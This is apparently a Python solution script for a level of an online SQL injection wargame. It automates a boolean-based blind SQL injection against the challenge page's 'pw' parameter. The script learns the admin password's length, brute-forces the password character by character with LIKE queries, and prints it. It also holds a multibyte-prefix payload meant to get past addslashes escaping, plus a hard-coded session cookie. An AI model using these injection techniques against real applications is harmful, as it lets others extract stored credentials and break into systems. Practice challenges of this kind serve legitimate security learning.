import requests
import string

# http://origin.shiflett.org/blog/2006/addslashes-versus-mysql-real-escape-string

url = "https://los.rubiya.kr/chall/orge_bad2f25db233a7542be75844e314e9f3.php"

payload = "' union select 'admin' #"
payload = chr(0xbf) + chr(0x27) + payload

def req(pw):
    res = requests.get(url, params={
        'pw': pw
    }, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

    return res.text

def leak(payload):
    resp = req(f"' || id='admin' && {payload}")

    return "hello admin" in resp.lower()

length = 1

while True:
    print("Trying:", length)
    
    if leak(f'length(pw)={length} #'):
        print("Length:", length)
        break

    length += 1

password = ''
charset = string.digits + string.ascii_letters

for _ in range(length):
    for char in charset:
        print("Trying:", char, '|', password)
  
        if leak(f"binary pw like '{password}{char}%' #"):
            password += char
            break

print("Password:", password)

print(req(password))